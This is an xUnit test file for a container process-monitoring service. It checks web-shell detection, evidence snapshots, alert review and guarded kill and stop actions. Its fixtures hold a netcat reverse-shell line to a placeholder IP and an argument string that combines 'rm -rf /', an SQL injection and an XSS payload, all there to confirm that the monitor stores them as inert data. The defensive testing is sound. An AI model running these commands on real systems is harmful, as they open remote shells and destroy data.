using Runova.ServerCore.Assistant;
using Runova.ServerCore.Contracts;
using Runova.ServerCore.Execution;
using Runova.ServerCore.ProcessWatch;
using static Runova.ServerCore.Tests.ProcessWatch.ProcessFixtures;

namespace Runova.ServerCore.Tests.ProcessWatch;

/// <summary>
/// The process watch on the pretend server (T038, D022): a quiet baseline, a Critical alert with
/// evidence that outlives the process, the same line counted on one row, Mark reviewed, the live
/// tree, Kill and Stop container.
/// </summary>
public sealed class ProcessWatchServiceTests
{
    private static CancellationToken Cancel => ProcessWatchKit.Cancel;

    [Fact]
    public async Task The_pretend_servers_normal_processes_stay_quiet()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();

        // nginx and its workers, node starting git, postgres, and shop-api-1's HEALTHCHECK mid-run.
        Assert.Equal(0, await kit.CheckAsync());
        Assert.Equal(0, await kit.CheckAsync());

        Assert.Empty(await kit.AlertsAsync());
        var report = await kit.EvidenceAsync();
        Assert.Empty(report.Items);
        Assert.Null(report.Problem);
        Assert.NotNull(report.LastCheckAtUnixMs);
    }

    [Fact]
    public async Task A_web_shell_raises_one_critical_alert_for_its_container_with_evidence_for_each_process()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        await kit.Processes.PlantWebShellAsync("shop-web-1", Cancel);

        Assert.Equal(2, await kit.CheckAsync());

        var alert = Assert.Single(await kit.AlertsAsync());
        Assert.Equal((AlertSeverity.Critical, "process:shop-web-1"), (alert.Severity, alert.Resource));
        var items = (await kit.EvidenceAsync()).Items.OrderBy(i => i.Pid).ToArray();
        Assert.Equal(
            [("sh", ProcessRule.WebRuntimeShell, "php-fpm started a shell"), ("nc", ProcessRule.PoolConnection, "Connected to 203.0.113.9:4444, a common mining pool port")],
            items.Select(i => (i.ProcessName, i.Reasons.Single().Rule, i.Reasons.Single().Text)).ToArray());
        Assert.All(items, item =>
        {
            Assert.Equal(("process:shop-web-1", "shop-web-1", "shop", ProcessEvidenceStatus.Open, true), (item.Resource, item.ContainerName, item.Stack, item.Status, item.StillRunning));
            Assert.Null(item.Snapshot);
        });
    }

    [Fact]
    public async Task The_alert_names_reasons_and_programs_but_never_a_command_line()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        await kit.Processes.PlantWebShellAsync("shop-web-1", Cancel);

        await kit.CheckAsync();

        var message = Assert.Single(await kit.AlertsAsync()).Message;
        Assert.Contains("php-fpm started a shell (sh)", message, StringComparison.Ordinal);
        Assert.DoesNotContain("-e /bin/sh", message, StringComparison.Ordinal);
        Assert.DoesNotContain("nc 203.0.113.9 4444", message, StringComparison.Ordinal);
    }

    [Fact]
    public async Task The_evidence_opens_with_its_snapshot_after_the_process_is_gone()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        var planted = await kit.Processes.PlantWebShellAsync("shop-web-1", Cancel);
        await kit.CheckAsync();
        var id = (await kit.EvidenceAsync()).Items.Single(i => i.ProcessName == "sh").Id;

        foreach (var process in planted)
        {
            kit.Processes.Remove(process.Pid);
        }

        await kit.CheckAsync();

        var evidence = await kit.OneAsync(id);
        Assert.False(evidence.StillRunning);
        Assert.Single(await kit.AlertsAsync());
        var snapshot = Assert.IsType<ProcessTreeInfo>(evidence.Snapshot);
        Assert.Equal("shop-web-1", snapshot.ContainerName);
        var shell = snapshot.Nodes.Single(n => n.Pid == planted[2].Pid);
        Assert.Equal(["sh", "-c", "nc 203.0.113.9 4444 -e /bin/sh"], shell.Argv);
        Assert.Equal(("www-data", 33), (shell.User, shell.Uid));
        Assert.Equal("php-fpm started a shell", Assert.Single(shell.Reasons).Text);
        var nc = snapshot.Nodes.Single(n => n.Pid == planted[3].Pid);
        Assert.Equal("203.0.113.9:4444", Assert.Single(nc.Connections).Remote);

        // Parents come before their children, and the container's main process is marked.
        var order = snapshot.Nodes.Select(n => n.Pid).ToList();
        Assert.True(order.IndexOf(planted[1].Pid) < order.IndexOf(planted[2].Pid));
        Assert.Single(snapshot.Nodes, n => n.Main);
    }

    [Fact]
    public async Task Hostile_command_lines_are_kept_byte_for_byte_as_data()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        var web = await kit.Processes.IdOfAsync("shop-web-1", Cancel);
        var main = await kit.Processes.MainPidAsync("shop-web-1", Cancel);
        string[] hostile = ["sh", "-c", "echo '$(rm -rf /)' `id` \"; DROP TABLE ProcessEvidence; --\"\nline two\r\n<img src=x onerror=alert(1)>", "'", "\"", "$HOME"];
        kit.Processes.Plant(P(30_000, main, "php-fpm", ["php-fpm: pool www"], "/usr/local/sbin/php-fpm", web, start: 76_000));
        kit.Processes.Plant(P(30_001, 30_000, "sh", hostile, "/bin/dash", web, start: 77_000));

        await kit.CheckAsync();

        var row = Assert.Single((await kit.EvidenceAsync()).Items);
        var evidence = await kit.OneAsync(row.Id);
        Assert.Equal(hostile, evidence.Snapshot!.Nodes.Single(n => n.Pid == 30_001).Argv);
        Assert.DoesNotContain("rm -rf", Assert.Single(await kit.AlertsAsync()).Message, StringComparison.Ordinal);
    }

    [Fact]
    public void The_watch_has_no_way_to_run_a_program()
    {
        // Nothing taken from a process can reach a shell: the watch is never given a runner.
        var parameters = typeof(ProcessWatchService).GetConstructors().SelectMany(c => c.GetParameters()).Select(p => p.ParameterType).ToList();

        Assert.DoesNotContain(typeof(IProcessRunner), parameters);
        Assert.DoesNotContain(typeof(IExecRunner), parameters);
    }

    [Fact]
    public async Task The_same_process_seen_again_changes_nothing()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        await kit.Processes.PlantWebShellAsync("shop-web-1", Cancel);
        await kit.CheckAsync();

        Assert.Equal(0, await kit.CheckAsync());

        Assert.All((await kit.EvidenceAsync()).Items, item => Assert.Equal(1, item.Occurrences));
        Assert.Equal(1, Assert.Single(await kit.AlertsAsync()).Occurrences);
    }

    [Fact]
    public async Task The_same_line_from_a_new_process_counts_on_the_same_row_and_raises_again()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        var planted = await kit.Processes.PlantWebShellAsync("shop-web-1", Cancel);
        await kit.CheckAsync();
        kit.Processes.Remove(planted[2].Pid);
        kit.Processes.Remove(planted[3].Pid);
        await kit.CheckAsync();

        kit.Processes.Plant(planted[2] with { Pid = planted[2].Pid + 100, StartTicks = planted[2].StartTicks + 9_000 });
        Assert.Equal(0, await kit.CheckAsync());

        var shell = (await kit.EvidenceAsync()).Items.Single(i => i.ProcessName == "sh");
        Assert.Equal((2, planted[2].Pid + 100, true), (shell.Occurrences, shell.Pid, shell.StillRunning));
        Assert.Equal(2, Assert.Single(await kit.AlertsAsync()).Occurrences);
    }

    [Fact]
    public async Task Marking_every_row_reviewed_resolves_the_alert_and_a_return_opens_it_again()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        var planted = await kit.Processes.PlantWebShellAsync("shop-web-1", Cancel);
        await kit.CheckAsync();
        var ids = (await kit.EvidenceAsync()).Items.OrderBy(i => i.Pid).Select(i => i.Id).ToArray();

        await kit.Watch.ReviewAsync([ids[0]], "Looked at it", "admin", Cancel);
        Assert.Single(await kit.AlertsAsync());

        var report = await kit.Watch.ReviewAsync([ids[1]], null, "admin", Cancel);
        Assert.Empty(await kit.AlertsAsync());
        Assert.Equal(0, report.OpenCount);
        var reviewed = (await kit.EvidenceAsync(new ProcessEvidenceQuery(IncludeReviewed: true))).Items.Single(i => i.Id == ids[0]);
        Assert.Equal((ProcessEvidenceStatus.Reviewed, "admin", "Looked at it"), (reviewed.Status, reviewed.ReviewedBy, reviewed.Note));
        Assert.NotNull(reviewed.ReviewedAtUnixMs);

        // Still running: the same process does not open its row again.
        await kit.CheckAsync();
        Assert.Empty(await kit.AlertsAsync());

        // The line comes back from a new process: open again, alert again.
        kit.Processes.Remove(planted[2].Pid);
        kit.Processes.Plant(planted[2] with { Pid = planted[2].Pid + 100, StartTicks = planted[2].StartTicks + 9_000 });
        await kit.CheckAsync();
        Assert.Single(await kit.AlertsAsync());
        Assert.Equal(ProcessEvidenceStatus.Open, (await kit.OneAsync(ids[0])).Status);
    }

    [Fact]
    public async Task A_side_process_using_a_core_for_ten_minutes_is_flagged_on_the_fake_clock()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        var web = await kit.Processes.IdOfAsync("shop-web-1", Cancel);
        var main = await kit.Processes.MainPidAsync("shop-web-1", Cancel);
        kit.Processes.Plant(P(31_000, main, "kswapd0", ["kswapd0"], "/usr/local/bin/kswapd0", web, start: 80_000));
        long used = 0;
        for (var minute = 0; minute < 10; minute++)
        {
            kit.Processes.SetCpu(31_000, used);
            Assert.Equal(0, await kit.CheckAsync());
            used += 60 * ProcFormats.UserHz;
        }

        kit.Processes.SetCpu(31_000, used);
        Assert.Equal(1, await kit.CheckAsync());

        var row = Assert.Single((await kit.EvidenceAsync()).Items);
        Assert.Equal((ProcessRule.SustainedCpu, "Used 100% CPU for 10 minutes"), (row.Reasons.Single().Rule, row.Reasons.Single().Text));
    }

    [Fact]
    public async Task Without_proc_the_report_says_why_and_nothing_is_raised()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        kit.Processes.Problem = "Process watch needs Linux.";

        await kit.CheckAsync();

        Assert.Equal("Process watch needs Linux.", (await kit.EvidenceAsync()).Problem);
        Assert.Empty(await kit.AlertsAsync());
    }

    [Fact]
    public async Task A_core_in_its_own_pid_namespace_says_so()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        kit.Processes.SeesContainers = false;

        await kit.CheckAsync();

        Assert.Equal(ProcessWatchService.NamespaceProblem, (await kit.EvidenceAsync()).Problem);
    }

    [Fact]
    public async Task The_live_tree_of_a_container_shows_chips_cpu_users_and_start_times()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        var planted = await kit.Processes.PlantWebShellAsync("shop-web-1", Cancel);
        await kit.CheckAsync();
        kit.Processes.SetCpu(planted[1].Pid, 3_000);
        await kit.CheckAsync();

        var tree = await kit.Watch.TreeAsync("shop-web-1", Cancel);

        Assert.Equal(("shop-web-1", null), (tree.ContainerName, tree.Problem));
        Assert.Equal(await kit.Processes.IdOfAsync("shop-web-1", Cancel), tree.ContainerId);
        var shell = tree.Nodes.Single(n => n.Pid == planted[2].Pid);
        Assert.Equal("php-fpm started a shell", Assert.Single(shell.Reasons).Text);
        Assert.Equal(planted[2].StartTicks, shell.StartTicks);
        Assert.True(shell.StartedAtUnixMs > 0);
        Assert.Equal(50.0, tree.Nodes.Single(n => n.Pid == planted[1].Pid).CpuPercent);
        Assert.True(tree.Nodes.Single(n => n.Main).Name == "nginx");
        Assert.DoesNotContain(tree.Nodes, n => n.Name == "dockerd");
    }

    [Fact]
    public async Task The_live_tree_of_an_unknown_container_says_so()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();

        var tree = await kit.Watch.TreeAsync("no-such-container", Cancel);

        Assert.Empty(tree.Nodes);
        Assert.Equal("That container is not running.", tree.Problem);
    }

    [Fact]
    public async Task Kill_sends_the_pid_and_start_time_only_and_the_process_goes()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        var planted = await kit.Processes.PlantWebShellAsync("shop-web-1", Cancel);
        var web = await kit.Processes.IdOfAsync("shop-web-1", Cancel);

        var done = await kit.Watch.KillAsync(web, planted[3].Pid, planted[3].StartTicks, Cancel);

        Assert.Equal($"Killed nc (PID {planted[3].Pid}) in shop-web-1.", done.Done);
        Assert.Equal([(planted[3].Pid, planted[3].StartTicks)], kit.Processes.Kills);
        Assert.DoesNotContain((await kit.Watch.TreeAsync("shop-web-1", Cancel)).Nodes, n => n.Pid == planted[3].Pid);
    }

    [Fact]
    public async Task Kill_refuses_what_it_must_not_touch()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        var planted = await kit.Processes.PlantWebShellAsync("shop-web-1", Cancel);
        var web = await kit.Processes.IdOfAsync("shop-web-1", Cancel);
        var api = await kit.Processes.IdOfAsync("shop-api-1", Cancel);
        var main = await kit.Processes.MainPidAsync("shop-web-1", Cancel);
        var table = await kit.Processes.ReadAsync(Cancel);
        long StartOf(int pid) => table.Processes.Single(p => p.Pid == pid).StartTicks;

        async Task<string> RefusedAsync(string? container, int pid, long start) =>
            (await Assert.ThrowsAsync<ProcessActionRefusedException>(() => kit.Watch.KillAsync(container, pid, start, Cancel))).Message;

        Assert.Equal("PID 1 is the system itself. It cannot be killed from here.", await RefusedAsync(null, 1, StartOf(1)));
        Assert.Equal("That is the Runova core itself.", await RefusedAsync(null, kit.Watch.CorePid, StartOf(kit.Watch.CorePid)));
        Assert.Equal("That is the container's main process. Stop the container instead.", await RefusedAsync(web, main, StartOf(main)));
        Assert.Equal("The process has already ended.", await RefusedAsync(web, planted[2].Pid, planted[2].StartTicks + 1));
        Assert.Equal("The process has already ended.", await RefusedAsync(web, 99_999, 5));
        Assert.Equal("The process is not in that container any more.", await RefusedAsync(api, planted[2].Pid, planted[2].StartTicks));
        Assert.Equal("The process is not in that container any more.", await RefusedAsync(null, planted[2].Pid, planted[2].StartTicks));
        Assert.Empty(kit.Processes.Kills);
    }

    [Fact]
    public async Task Stop_container_stops_it_through_docker_by_id()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        var web = await kit.Processes.IdOfAsync("shop-web-1", Cancel);
        kit.Docker.Changes.Clear();

        var done = await kit.Watch.StopAsync(web, Cancel);

        Assert.Equal("Stopped shop-web-1. The site it serves is down until you start it again.", done.Done);
        Assert.Contains("stop shop-web-1", kit.Docker.Changes);
        await Assert.ThrowsAsync<ProcessActionRefusedException>(() => kit.Watch.StopAsync(new string('f', 64), Cancel));
    }
}
